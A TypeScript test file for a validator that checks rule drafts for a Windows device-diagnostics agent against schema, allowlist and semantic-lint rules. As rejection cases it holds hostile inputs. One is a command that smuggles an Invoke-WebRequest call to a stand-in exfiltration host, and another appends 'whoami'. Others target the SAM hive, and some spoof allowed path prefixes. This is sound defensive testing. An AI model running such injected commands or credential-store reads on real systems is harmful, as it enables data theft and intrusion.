/**
 * Matrix tests for the MCP-local rule draft validator: schema layer, guardrail
 * layer (agent matching semantics), and the semantic lint that catches
 * schema-valid-but-silently-dead rules.
 */
import { describe, it, expect } from 'vitest';
import { validateRuleDraft, IME_LOG_DERIVED_EVENT_TYPES, type ValidationFinding } from '../rule-validation.js';

const errors = (findings: ValidationFinding[]) => findings.filter((f) => f.level === 'error').map((f) => f.message);
const warnings = (findings: ValidationFinding[]) => findings.filter((f) => f.level === 'warning').map((f) => f.message);

function validGather(): Record<string, unknown> {
  return {
    ruleId: 'GATHER-DEVICE-101',
    title: 'Pending file renames',
    collectorType: 'registry',
    target: 'HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Component Based Servicing\\RebootPending',
    trigger: 'startup',
    outputEventType: 'gather_pending_file_renames',
  };
}

function validAnalyze(): Record<string, unknown> {
  return {
    ruleId: 'ANALYZE-APP-101',
    title: 'Repeated install failures',
    severity: 'high',
    category: 'apps',
    baseConfidence: 55,
    confidenceThreshold: 50,
    conditions: [
      {
        signal: 'app_retry_storm',
        source: 'event_count',
        eventType: 'app_install_failed',
        dataField: 'appId',
        operator: 'count_per_group_gte',
        value: '3',
        required: true,
      },
    ],
    explanation: 'App {{appName}} failed repeatedly (last error {{errorCode}}).',
  };
}

describe('type detection', () => {
  it('detects gather via collectorType and analyze via conditions', () => {
    expect(validateRuleDraft(validGather()).ruleType).toBe('gather');
    expect(validateRuleDraft(validAnalyze()).ruleType).toBe('analyze');
  });

  it('unknown shape yields a single explanatory error', () => {
    const r = validateRuleDraft({ title: 'what am I' });
    expect(r.ruleType).toBe('unknown');
    expect(r.valid).toBe(false);
    expect(r.findings).toHaveLength(1);
  });
});

describe('schema layer', () => {
  it('valid drafts pass', () => {
    expect(validateRuleDraft(validGather()).valid).toBe(true);
    expect(validateRuleDraft(validAnalyze()).valid).toBe(true);
  });

  it('missing required fields fail with schema errors', () => {
    const gather = validGather();
    delete gather.outputEventType;
    expect(errors(validateRuleDraft(gather).findings).some((m) => m.includes('outputEventType'))).toBe(true);

    const analyze = validAnalyze();
    delete analyze.explanation;
    expect(errors(validateRuleDraft(analyze).findings).some((m) => m.includes('explanation'))).toBe(true);
  });

  it('enum violations and unknown properties fail', () => {
    const bad = validAnalyze();
    bad.severity = 'catastrophic';
    (bad as Record<string, unknown>).madeUpField = 1;
    const msgs = errors(validateRuleDraft(bad).findings);
    expect(msgs.some((m) => m.includes('/severity'))).toBe(true);
    expect(msgs.some((m) => m.includes('additional'))).toBe(true);
  });

  it('bad ruleId pattern fails', () => {
    const bad = validGather();
    bad.ruleId = 'GATHER-device-1';
    expect(errors(validateRuleDraft(bad).findings).some((m) => m.includes('/ruleId'))).toBe(true);
  });
});

describe('gather guardrails (agent matching semantics)', () => {
  it('accepts an allow-listed registry target with hive prefix', () => {
    expect(validateRuleDraft(validGather()).valid).toBe(true);
  });

  it('rejects a registry target outside the allowlist', () => {
    const bad = validGather();
    bad.target = 'HKLM\\SOFTWARE\\Contoso\\Secrets';
    expect(errors(validateRuleDraft(bad).findings).some((m) => m.includes('registry target'))).toBe(true);
  });

  it('rejects prefix spoofing (segment boundary)', () => {
    const bad = validGather();
    bad.target = 'HKLM\\SOFTWARE\\Microsoft\\EnrollmentsEvil\\x'; // "...\\Enrollments" is allowed, "EnrollmentsEvil" is not
    expect(validateRuleDraft(bad).valid).toBe(false);
  });

  it('rejects hard-blocked file paths even though C:\\Users is not in filePrefixes', () => {
    const bad = validGather();
    bad.collectorType = 'file';
    bad.target = 'C:\\Users\\admin\\secret.txt';
    expect(errors(validateRuleDraft(bad).findings).some((m) => m.includes('hard-blocked'))).toBe(true);
  });

  // %LOGGED_ON_USER_PROFILE% releases the C:\Users hard block for AppData\Local and
  // AppData\Roaming — and only releases it. The allowlist still decides, which is what
  // the agent does (GatherRuleGuards.IsFilePathAllowed) and what the portal shows.
  it('accepts a userProfileFilePrefixes folder below %LOGGED_ON_USER_PROFILE%', () => {
    const ok = validGather();
    ok.collectorType = 'logparser';
    ok.target = '%LOGGED_ON_USER_PROFILE%\\AppData\\Local\\RealmJoin\\tray*.log';
    ok.parameters = { pattern: '(?<msg>SSO)', format: 'text' };
    expect(errors(validateRuleDraft(ok).findings).some((m) => m.includes('guardrails'))).toBe(false);
  });

  it('rejects an unlisted vendor folder below %LOGGED_ON_USER_PROFILE%\\AppData', () => {
    const bad = validGather();
    bad.collectorType = 'file';
    bad.target = '%LOGGED_ON_USER_PROFILE%\\AppData\\Local\\SomeApp\\data.json';
    expect(errors(validateRuleDraft(bad).findings).some((m) => m.includes('not under any allowed file prefix'))).toBe(true);
  });

  it('rejects %LOGGED_ON_USER_PROFILE% outside AppData as hard-blocked', () => {
    const bad = validGather();
    bad.collectorType = 'file';
    bad.target = '%LOGGED_ON_USER_PROFILE%\\Documents\\secret.txt';
    expect(errors(validateRuleDraft(bad).findings).some((m) => m.includes('hard-blocked'))).toBe(true);
  });

  it('rejects a sibling of a userProfileFilePrefixes folder (segment boundary)', () => {
    const bad = validGather();
    bad.collectorType = 'file';
    bad.target = '%LOGGED_ON_USER_PROFILE%\\AppData\\Local\\RealmJoinEvil\\tray.log';
    expect(validateRuleDraft(bad).valid).toBe(false);
  });

  // The agent expands environment variables before guarding, so a target spelled with
  // %ProgramData% must not be reported as blocked — there are live rules doing this.
  it('accepts an allow-listed path spelled with %ProgramData%', () => {
    const ok = validGather();
    ok.collectorType = 'logparser';
    ok.target = '%ProgramData%\\Microsoft\\IntuneManagementExtension\\Logs\\HPReports\\HP Image Assistant.log';
    ok.parameters = { pattern: '(?<msg>x)', format: 'text' };
    expect(errors(validateRuleDraft(ok).findings).some((m) => m.includes('guardrails'))).toBe(false);
  });

  // diagnosticsPathPrefixes governs admin-configured diagnostics paths, not collectors:
  // the agent guards logparser against filePrefixes alone.
  it('rejects a logparser target that only diagnosticsPathPrefixes would allow', () => {
    const bad = validGather();
    bad.collectorType = 'logparser';
    bad.target = 'C:\\Install\\Log\\setup.log';
    bad.parameters = { pattern: '(?<msg>x)', format: 'text' };
    expect(errors(validateRuleDraft(bad).findings).some((m) => m.includes('not under any allowed file prefix'))).toBe(true);
  });

  it('rejects the registry-hive store path (System32\\config) as hard-blocked', () => {
    const bad = validGather();
    bad.collectorType = 'file';
    bad.target = 'C:\\Windows\\System32\\config\\SAM';
    expect(errors(validateRuleDraft(bad).findings).some((m) => m.includes('hard-blocked'))).toBe(true);
  });

  it('validates json/xml targets with file-path semantics', () => {
    const okJson = validGather();
    okJson.collectorType = 'json';
    okJson.target = 'C:\\ProgramData\\Microsoft\\IntuneManagementExtension\\Logs\\state.json';
    expect(validateRuleDraft(okJson).valid).toBe(true);

    const blockedJson = validGather();
    blockedJson.collectorType = 'json';
    blockedJson.target = 'C:\\Users\\admin\\AppData\\Local\\app\\state.json';
    expect(errors(validateRuleDraft(blockedJson).findings).some((m) => m.includes('hard-blocked'))).toBe(true);

    const badXml = validGather();
    badXml.collectorType = 'xml';
    badXml.target = 'D:\\NotAllowed\\config.xml';
    expect(errors(validateRuleDraft(badXml).findings).some((m) => m.includes('allowed file prefix'))).toBe(true);
  });

  it('rejects hard-blocked command patterns and over-length commands', () => {
    const blocked = validGather();
    blocked.collectorType = 'command_allowlisted';
    blocked.target = 'Get-Tpm; Invoke-WebRequest -Uri https://exfil.example';
    expect(errors(validateRuleDraft(blocked).findings).some((m) => m.includes('hard-blocked pattern'))).toBe(true);

    const long = validGather();
    long.collectorType = 'command_allowlisted';
    long.target = 'Get-Something ' + 'a'.repeat(2100);
    expect(errors(validateRuleDraft(long).findings).some((m) => m.includes('character hard limit'))).toBe(true);
  });

  it('still accepts allowlisted commands that contain no blocked pattern', () => {
    const ok = validGather();
    ok.collectorType = 'command_allowlisted';
    // must not be caught by the "certutil -urlcache" pattern
    ok.target = 'certutil -store My';
    expect(validateRuleDraft(ok).valid).toBe(true);
  });

  it('rejects activePhases + activeFromPhase set together (backend 400 parity)', () => {
    const bad = validGather();
    bad.activePhases = ['DeviceSetup'];
    bad.activeFromPhase = 'AccountSetup';
    expect(errors(validateRuleDraft(bad).findings).some((m) => m.includes('mutually exclusive'))).toBe(true);

    const okPhases = validGather();
    okPhases.activePhases = ['DeviceSetup'];
    expect(validateRuleDraft(okPhases).valid).toBe(true);

    const okFrom = validGather();
    okFrom.activeFromPhase = 'AccountSetup';
    expect(validateRuleDraft(okFrom).valid).toBe(true);
  });

  it('accepts an allow-listed file target and rejects others', () => {
    const ok = validGather();
    ok.collectorType = 'file';
    ok.target = 'C:\\ProgramData\\Microsoft\\IntuneManagementExtension\\Logs\\IntuneManagementExtension.log';
    expect(validateRuleDraft(ok).valid).toBe(true);

    const bad = validGather();
    bad.collectorType = 'file';
    bad.target = 'C:\\Temp\\anything.log';
    expect(validateRuleDraft(bad).valid).toBe(false);
  });

  it('WMI: prefix must be whitespace-bounded', () => {
    const ok = validGather();
    ok.collectorType = 'wmi';
    ok.target = 'SELECT * FROM Win32_BIOS WHERE PrimaryBIOS = TRUE';
    expect(validateRuleDraft(ok).valid).toBe(true);

    const spoof = validGather();
    spoof.collectorType = 'wmi';
    spoof.target = 'SELECT * FROM Win32_BIOSX';
    expect(validateRuleDraft(spoof).valid).toBe(false);
  });

  it('WMI: property projection of an allowed class is admitted', () => {
    const single = validGather();
    single.collectorType = 'wmi';
    single.target = 'SELECT BatteryStatus FROM Win32_Battery';
    expect(validateRuleDraft(single).valid).toBe(true);

    const multi = validGather();
    multi.collectorType = 'wmi';
    multi.target = 'SELECT BatteryStatus, EstimatedChargeRemaining FROM Win32_Battery WHERE BatteryStatus = 1';
    expect(validateRuleDraft(multi).valid).toBe(true);
  });

  it('WMI: projection of a disallowed class and star-in-list are rejected', () => {
    const badClass = validGather();
    badClass.collectorType = 'wmi';
    badClass.target = 'SELECT Name FROM Win32_Process';
    expect(validateRuleDraft(badClass).valid).toBe(false);

    const starMix = validGather();
    starMix.collectorType = 'wmi';
    starMix.target = 'SELECT *, Name FROM Win32_BIOS';
    expect(validateRuleDraft(starMix).valid).toBe(false);
  });

  it('WMI: leading whitespace is trimmed like the agent does (no false positive)', () => {
    const padded = validGather();
    padded.collectorType = 'wmi';
    padded.target = '  SELECT * FROM Win32_BIOS';
    expect(validateRuleDraft(padded).valid).toBe(true);
  });

  it('commands match exactly — extra arguments are rejected', () => {
    const ok = validGather();
    ok.collectorType = 'command_allowlisted';
    ok.target = 'dsregcmd /status';
    expect(validateRuleDraft(ok).valid).toBe(true);

    const bad = validGather();
    bad.collectorType = 'command_allowlisted';
    bad.target = 'dsregcmd /status; whoami';
    expect(validateRuleDraft(bad).valid).toBe(false);
  });

  it('event log: hard-blocked channels rejected, allow-listed channel with /Admin suffix accepted', () => {
    const blocked = validGather();
    blocked.collectorType = 'eventlog';
    blocked.target = 'Security';
    expect(errors(validateRuleDraft(blocked).findings).some((m) => m.includes('hard-blocked'))).toBe(true);

    const ok = validGather();
    ok.collectorType = 'eventlog';
    ok.target = 'Microsoft-Windows-DeviceManagement-Enterprise-Diagnostics-Provider/Admin';
    expect(validateRuleDraft(ok).valid).toBe(true);
  });
});

describe('logparser parameter lint', () => {
  function logparserRule(parameters: Record<string, unknown>): Record<string, unknown> {
    const r = validGather();
    r.collectorType = 'logparser';
    r.target = 'C:\\Windows\\Logs\\CustomApp\\install.log';
    r.parameters = parameters;
    return r;
  }

  it('missing pattern is an error', () => {
    expect(errors(validateRuleDraft(logparserRule({})).findings).some((m) => m.includes('parameters.pattern'))).toBe(true);
  });

  it('non-compiling pattern is an error', () => {
    expect(errors(validateRuleDraft(logparserRule({ pattern: '([unclosed' })).findings)
      .some((m) => m.includes('does not compile'))).toBe(true);
  });

  it('valid pattern yields the .NET/case-sensitivity info pointing to test_rule(mode="log_pattern")', () => {
    const r = validateRuleDraft(logparserRule({ pattern: '(?<level>ERROR)', format: 'text' }));
    expect(r.valid).toBe(true);
    expect(r.findings.some((f) => f.level === 'info' && f.message.includes('test_rule(mode="log_pattern"'))).toBe(true);
  });

  it('unknown format value warns (agent silently treats it as cmtrace)', () => {
    expect(warnings(validateRuleDraft(logparserRule({ pattern: 'x', format: 'json' })).findings)
      .some((m) => m.includes('CMTrace mode'))).toBe(true);
  });
});

describe('gather semantic lint', () => {
  it('interval without intervalSeconds is an error; on_event without triggerEventType is an error', () => {
    const a = validGather();
    a.trigger = 'interval';
    expect(errors(validateRuleDraft(a).findings).some((m) => m.includes('intervalSeconds'))).toBe(true);

    const b = validGather();
    b.trigger = 'on_event';
    expect(errors(validateRuleDraft(b).findings).some((m) => m.includes('triggerEventType'))).toBe(true);
  });

  it('outputEventType colliding with a built-in event type warns', () => {
    const bad = validGather();
    bad.outputEventType = 'app_install_failed';
    expect(warnings(validateRuleDraft(bad).findings).some((m) => m.includes('collides'))).toBe(true);
  });

  it('outputEventType without gather_ prefix warns', () => {
    const r = validGather();
    r.outputEventType = 'pending_file_renames';
    expect(warnings(validateRuleDraft(r).findings).some((m) => m.includes('gather_'))).toBe(true);
  });
});

describe('analyze semantic lint', () => {
  it('unreachable threshold is an error, above-base-with-factors is info', () => {
    const dead = validAnalyze();
    dead.confidenceThreshold = 90;
    dead.baseConfidence = 50;
    expect(errors(validateRuleDraft(dead).findings).some((m) => m.includes('never fire'))).toBe(true);

    const corroborated = validAnalyze();
    corroborated.confidenceThreshold = 60;
    corroborated.confidenceFactors = [{ signal: 'enrollment_failed', condition: 'count >= 1', weight: 15 }];
    const r = validateRuleDraft(corroborated);
    expect(r.valid).toBe(true);
    expect(r.findings.some((f) => f.level === 'info' && f.message.includes('confidence factors'))).toBe(true);
  });

  it('non-evaluable factor condition shapes are errors', () => {
    for (const condition of ['count > 3', 'Count >= 3', 'phase_duration >= 30', 'always']) {
      const bad = validAnalyze();
      bad.confidenceFactors = [{ signal: 'x', condition, weight: 10 }];
      expect(errors(validateRuleDraft(bad).findings).some((m) => m.includes('not evaluable')), condition).toBe(true);
    }
  });

  it('"exists" factor pointing at a non-existent signal warns', () => {
    const bad = validAnalyze();
    bad.confidenceFactors = [{ signal: 'no_such_signal', condition: 'exists', weight: 10 }];
    expect(warnings(validateRuleDraft(bad).findings).some((m) => m.includes('no_such_signal'))).toBe(true);
  });

  it('unknown event types warn; gather_ event types are info', () => {
    const unknown = validAnalyze();
    (unknown.conditions as Array<Record<string, unknown>>)[0].eventType = 'made_up_event';
    expect(warnings(validateRuleDraft(unknown).findings).some((m) => m.includes('made_up_event'))).toBe(true);

    const gatherRef = validAnalyze();
    (gatherRef.conditions as Array<Record<string, unknown>>)[0].eventType = 'gather_pending_file_renames';
    const r = validateRuleDraft(gatherRef);
    expect(r.valid).toBe(true);
    expect(r.findings.some((f) => f.level === 'info' && f.message.includes('gather_'))).toBe(true);
  });

  it('duplicate signals and correlation without joinField are errors', () => {
    const dup = validAnalyze();
    (dup.conditions as Array<Record<string, unknown>>).push({
      signal: 'app_retry_storm', source: 'event_type', eventType: 'os_info', operator: 'exists', value: '',
    });
    expect(errors(validateRuleDraft(dup).findings).some((m) => m.includes('duplicate signal'))).toBe(true);

    const corr = validAnalyze();
    (corr.conditions as Array<Record<string, unknown>>)[0] = {
      signal: 'pair', source: 'event_correlation', eventType: 'app_install_started', correlateEventType: 'app_install_failed',
    };
    expect(errors(validateRuleDraft(corr).findings).some((m) => m.includes('joinField'))).toBe(true);
  });

  it('clock_skew: missing/unknown skewMetric, bad operator, bad threshold are errors; {{skewSummary}} resolves', () => {
    const missingMetric = validAnalyze();
    (missingMetric.conditions as Array<Record<string, unknown>>)[0] = {
      signal: 'clock_jump', source: 'clock_skew', operator: 'gte', value: '300', required: true,
    };
    expect(errors(validateRuleDraft(missingMetric).findings).some((m) => m.includes('skewMetric'))).toBe(true);

    const badOperator = validAnalyze();
    (badOperator.conditions as Array<Record<string, unknown>>)[0] = {
      signal: 'clock_jump', source: 'clock_skew', skewMetric: 'clock_jump', operator: 'lt', value: '300', required: true,
    };
    expect(errors(validateRuleDraft(badOperator).findings).some((m) => m.includes('gt/gte'))).toBe(true);

    const badThreshold = validAnalyze();
    (badThreshold.conditions as Array<Record<string, unknown>>)[0] = {
      signal: 'clock_jump', source: 'clock_skew', skewMetric: 'clock_jump', operator: 'gte', value: '-5', required: true,
    };
    expect(errors(validateRuleDraft(badThreshold).findings).some((m) => m.includes('positive numeric'))).toBe(true);

    const noisy = validAnalyze();
    (noisy.conditions as Array<Record<string, unknown>>)[0] = {
      signal: 'clock_jump', source: 'clock_skew', skewMetric: 'clock_jump', operator: 'gte', value: '30', required: true,
    };
    expect(warnings(validateRuleDraft(noisy).findings).some((m) => m.includes('upload-latency noise'))).toBe(true);

    const good = validAnalyze();
    (good.conditions as Array<Record<string, unknown>>)[0] = {
      signal: 'clock_jump', source: 'clock_skew', skewMetric: 'clock_jump', operator: 'gte', value: '300', required: true,
    };
    good.explanation = 'This device {{skewSummary}}.';
    const r = validateRuleDraft(good);
    expect(errors(r.findings)).toEqual([]);
    expect(warnings(r.findings).filter((m) => m.includes('{{'))).toEqual([]);
  });

  it('invalid regex is an error; unanchored not_regex warns', () => {
    const bad = validAnalyze();
    (bad.conditions as Array<Record<string, unknown>>)[0] = {
      signal: 's', source: 'event_data', eventType: 'app_install_failed', dataField: 'errorCode', operator: 'regex', value: '([unclosed',
    };
    expect(errors(validateRuleDraft(bad).findings).some((m) => m.includes('not a valid regex'))).toBe(true);

    const unanchored = validAnalyze();
    (unanchored.conditions as Array<Record<string, unknown>>)[0] = {
      signal: 's', source: 'event_data_array', eventType: 'provisioning_package_scan', dataField: 'artifacts',
      itemField: 'identity', operator: 'not_regex', value: 'Microsoft\\.Windows',
    };
    expect(warnings(validateRuleDraft(unanchored).findings).some((m) => m.includes('anchored'))).toBe(true);
  });

  it('unresolvable {{tokens}} warn, resolvable ones (dataField/auto/signal) do not', () => {
    const r = validateRuleDraft(validAnalyze());
    // {{appName}} + {{errorCode}} are auto-captured fields → no warning.
    expect(warnings(r.findings).filter((m) => m.includes('{{'))).toEqual([]);

    const bad = validAnalyze();
    bad.explanation = 'Value is {{nonexistent_token}}.';
    expect(warnings(validateRuleDraft(bad).findings).some((m) => m.includes('nonexistent_token'))).toBe(true);

    // event_data_array evidence carries the matched element under field=itemField, so the
    // engine interpolates {{itemField}} at runtime — the lint must not flag it (SEC-005/006).
    const arrayRule = validAnalyze();
    (arrayRule.conditions as Array<Record<string, unknown>>)[0] = {
      signal: 'ppkg_not_allowlisted', source: 'event_data_array', eventType: 'provisioning_package_scan',
      dataField: 'artifacts', itemField: 'identity', operator: 'not_regex',
      value: '^(?:Microsoft\\.Windows\\.Cosa)\\b', required: true,
    };
    arrayRule.explanation = 'Unexpected package: {{identity}}';
    expect(warnings(validateRuleDraft(arrayRule).findings).some((m) => m.includes('{{identity}}'))).toBe(false);
  });

  it('qualified {{signal.key}} tokens resolve only from keys their condition source records', () => {
    const rule = validAnalyze();
    rule.explanation = 'Started {{app_retry_storm.count}} times (threshold {{app_retry_storm.threshold}}).';
    expect(warnings(validateRuleDraft(rule).findings).filter((m) => m.includes('{{'))).toEqual([]);

    rule.explanation = 'Took {{app_retry_storm.durationSeconds}} s; {{missing_signal.count}}.';
    const w = warnings(validateRuleDraft(rule).findings);
    expect(w.some((m) => m.includes('{{app_retry_storm.durationSeconds}}') && m.includes('never records "durationSeconds"'))).toBe(true);
    expect(w.some((m) => m.includes('{{missing_signal.count}}') && m.includes('no condition has the signal'))).toBe(true);
  });

  it('presentation templates are linted like the explanation and need a valid shape', () => {
    const rule = validAnalyze();
    rule.presentation = {
      role: 'cause',
      summary: '{{app_retry_storm.appName}} was started {{app_retry_storm.count}} times',
      subject: { kind: 'app', key: '{{app_retry_storm.groupKey}}', name: '{{app_retry_storm.appName}}' },
      facts: [{ label: 'Install starts', value: '{{app_retry_storm.count}}', format: 'number' }],
    };
    const ok = validateRuleDraft(rule);
    expect(errors(ok.findings)).toEqual([]);
    expect(warnings(ok.findings).filter((m) => m.includes('{{') || m.includes('presentation'))).toEqual([]);
    expect(ok.findings.some((f) => f.message.startsWith('No presentation block'))).toBe(false);

    rule.presentation = { role: 'cause', facts: [{ label: 'Bad', value: '{{nope.count}}' }] };
    expect(warnings(validateRuleDraft(rule).findings).some((m) => m.startsWith('presentation.facts[0].value references {{nope.count}}'))).toBe(true);

    rule.presentation = { role: 'verdict' };
    expect(errors(validateRuleDraft(rule).findings).some((m) => m.includes('role'))).toBe(true);
  });

  it('a subject must read one signal through qualified tokens', () => {
    const rule = validAnalyze();
    rule.presentation = { role: 'cause', subject: { kind: 'app', key: '{{appId}}', name: '{{appName}}' } };
    expect(warnings(validateRuleDraft(rule).findings).some((m) => m.includes('bare token'))).toBe(true);

    rule.conditions = [
      ...(rule.conditions as unknown[]),
      { signal: 'failed', source: 'event_type', eventType: 'app_install_failed', dataField: 'appName', operator: 'exists', value: '' },
    ];
    rule.presentation = { role: 'cause', subject: { kind: 'app', key: '{{app_retry_storm.groupKey}}', name: '{{failed.appName}}' } };
    expect(warnings(validateRuleDraft(rule).findings).some((m) => m.includes('different signals'))).toBe(true);
  });

  it('a rule without a presentation block gets an info hint', () => {
    expect(validateRuleDraft(validAnalyze()).findings.some((f) => f.level === 'info' && f.message.startsWith('No presentation block'))).toBe(true);
  });

  it('markSessionAsFailedDefault=true yields an info finding', () => {
    const ko = validAnalyze();
    ko.markSessionAsFailedDefault = true;
    expect(validateRuleDraft(ko).findings.some((f) => f.level === 'info' && f.message.includes('KO criterion'))).toBe(true);
  });
});

describe('evaluateOn (interim evaluation) lint', () => {
  it('schema accepts the trigger grammar and rejects malformed triggers', () => {
    const ok = validAnalyze();
    ok.evaluateOn = ['enrollment_end', 'whiteglove_sealed', 'on_event:hybrid_login_pending'];
    expect(errors(validateRuleDraft(ok).findings)).toEqual([]);

    for (const bad of ['phase_exit:AccountSetup', 'on_event:', 'on_event:Not-Snake', 'always']) {
      const r = validateRuleDraft({ ...validAnalyze(), evaluateOn: [bad] });
      expect(r.valid, bad).toBe(false);
    }
  });

  it('terminal-precondition trap warns when combined with an interim trigger', () => {
    const trap = validAnalyze();
    trap.evaluateOn = ['enrollment_end', 'on_event:hybrid_login_pending'];
    trap.preconditions = [
      { source: 'event_data', eventType: 'enrollment_complete', operator: 'not_exists' },
    ];
    expect(warnings(validateRuleDraft(trap).findings).some((m) => m.includes('passes trivially mid-run'))).toBe(true);

    // Without an interim trigger the same precondition is fine — no warning.
    const terminalOnly = validAnalyze();
    terminalOnly.preconditions = [
      { source: 'event_data', eventType: 'enrollment_complete', operator: 'not_exists' },
    ];
    expect(warnings(validateRuleDraft(terminalOnly).findings).some((m) => m.includes('passes trivially mid-run'))).toBe(false);
  });

  it('unknown on_event types warn, hard-blocked high-frequency types are ERRORS', () => {
    const unknown = validAnalyze();
    unknown.evaluateOn = ['enrollment_end', 'on_event:made_up_event'];
    expect(warnings(validateRuleDraft(unknown).findings).some((m) => m.includes('made_up_event'))).toBe(true);

    // Every blocked type from the guardrails mirror must produce an ERROR (valid=false) —
    // a warning would not stop an end user.
    for (const blocked of [
      'performance_snapshot', 'agent_metrics_snapshot', 'download_progress', 'network_state_change',
      'network_connectivity_check', 'log_entry', 'agent_trace', 'stall_probe_check',
    ]) {
      const hot = validAnalyze();
      hot.evaluateOn = ['enrollment_end', `on_event:${blocked}`];
      const r = validateRuleDraft(hot);
      expect(r.valid, blocked).toBe(false);
      expect(errors(r.findings).some((m) => m.includes('HARD-BLOCKED')), blocked).toBe(true);
    }
  });

  it('KO with interim-only triggers warns (the KO would never apply)', () => {
    const ko = validAnalyze();
    ko.markSessionAsFailedDefault = true;
    ko.evaluateOn = ['on_event:hybrid_login_pending'];
    expect(warnings(validateRuleDraft(ko).findings).some((m) => m.includes('never apply'))).toBe(true);

    // With enrollment_end included the KO has a home — no warning.
    const withTerminal = validAnalyze();
    withTerminal.markSessionAsFailedDefault = true;
    withTerminal.evaluateOn = ['enrollment_end', 'on_event:hybrid_login_pending'];
    expect(warnings(validateRuleDraft(withTerminal).findings).some((m) => m.includes('never apply'))).toBe(false);
  });
});

describe('reserved built-in namespace', () => {
  it('warns for numeric built-in-shaped IDs (backend rejects tenant creates with 409)', () => {
    const a = validateRuleDraft(validAnalyze()); // ANALYZE-APP-101
    expect(a.valid).toBe(true); // warning only — platform built-ins legitimately live here
    expect(warnings(a.findings).some((m) => m.includes('reserved built-in namespace'))).toBe(true);

    const g = validateRuleDraft(validGather()); // GATHER-DEVICE-101
    expect(warnings(g.findings).some((m) => m.includes('reserved built-in namespace'))).toBe(true);
  });

  it('case variants are covered', () => {
    const r = validateRuleDraft({ ...validAnalyze(), ruleId: 'ANALYZE-SEC-002' });
    expect(warnings(r.findings).some((m) => m.includes("'ANALYZE-SEC-002'"))).toBe(true);
  });

  it('the CUSTOM category is the sanctioned tenant namespace and stays clean', () => {
    const a = validateRuleDraft({ ...validAnalyze(), ruleId: 'ANALYZE-CUSTOM-001' });
    expect(warnings(a.findings).some((m) => m.includes('reserved built-in namespace'))).toBe(false);

    const g = validateRuleDraft({ ...validGather(), ruleId: 'GATHER-CUSTOM-101' });
    expect(warnings(g.findings).some((m) => m.includes('reserved built-in namespace'))).toBe(false);
  });
});

describe('absence lint (IME-log-derived not_exists)', () => {
  const absenceRule = (extra: Record<string, unknown> = {}): Record<string, unknown> => ({
    ...validAnalyze(),
    ruleId: 'ANALYZE-CUSTOM-004',
    conditions: [
      { signal: 'desktop', source: 'event_type', eventType: 'desktop_arrived', operator: 'exists', value: '', required: true },
      { signal: 'no_token', source: 'event_type', eventType: 'ime_user_token_acquired', operator: 'not_exists', value: '', required: true },
    ],
    ...extra,
  });

  it('warns on a required not_exists of an IME-log-derived event without the tracker precondition', () => {
    const r = validateRuleDraft(absenceRule());
    expect(r.valid).toBe(true);
    const w = warnings(r.findings);
    expect(w.some((m) => m.includes('conditions[1]') && m.includes('ime_user_token_acquired') && m.includes('ime_tracker_degraded'))).toBe(true);
  });

  it('is silent once the ime_tracker_degraded not_exists precondition is present', () => {
    const r = validateRuleDraft(absenceRule({
      preconditions: [{ source: 'event_data', eventType: 'ime_tracker_degraded', operator: 'not_exists' }],
    }));
    expect(warnings(r.findings).some((m) => m.includes('ime_tracker_degraded'))).toBe(false);
  });

  it('does not fire for optional conditions, field-level absence, or non-IME event types', () => {
    const optional = absenceRule();
    (optional.conditions as Array<Record<string, unknown>>)[1].required = false;
    expect(warnings(validateRuleDraft(optional).findings).some((m) => m.includes('IME-log-derived'))).toBe(false);

    const fieldLevel = absenceRule();
    (fieldLevel.conditions as Array<Record<string, unknown>>)[1] = {
      signal: 'no_field', source: 'event_data', eventType: 'app_install_failed', dataField: 'appId', operator: 'not_exists', value: '', required: true,
    };
    expect(warnings(validateRuleDraft(fieldLevel).findings).some((m) => m.includes('IME-log-derived'))).toBe(false);

    const terminal = absenceRule();
    (terminal.conditions as Array<Record<string, unknown>>)[1].eventType = 'enrollment_complete';
    expect(warnings(validateRuleDraft(terminal).findings).some((m) => m.includes('IME-log-derived'))).toBe(false);
  });

  it('reads the IME-derived list from the baked guardrails mirror', () => {
    expect(IME_LOG_DERIVED_EVENT_TYPES.has('ime_user_token_acquired')).toBe(true);
    expect(IME_LOG_DERIVED_EVENT_TYPES.has('app_install_failed')).toBe(true);
    expect(IME_LOG_DERIVED_EVENT_TYPES.has('enrollment_complete')).toBe(false);
    expect(IME_LOG_DERIVED_EVENT_TYPES.size).toBeGreaterThan(10);
  });
});
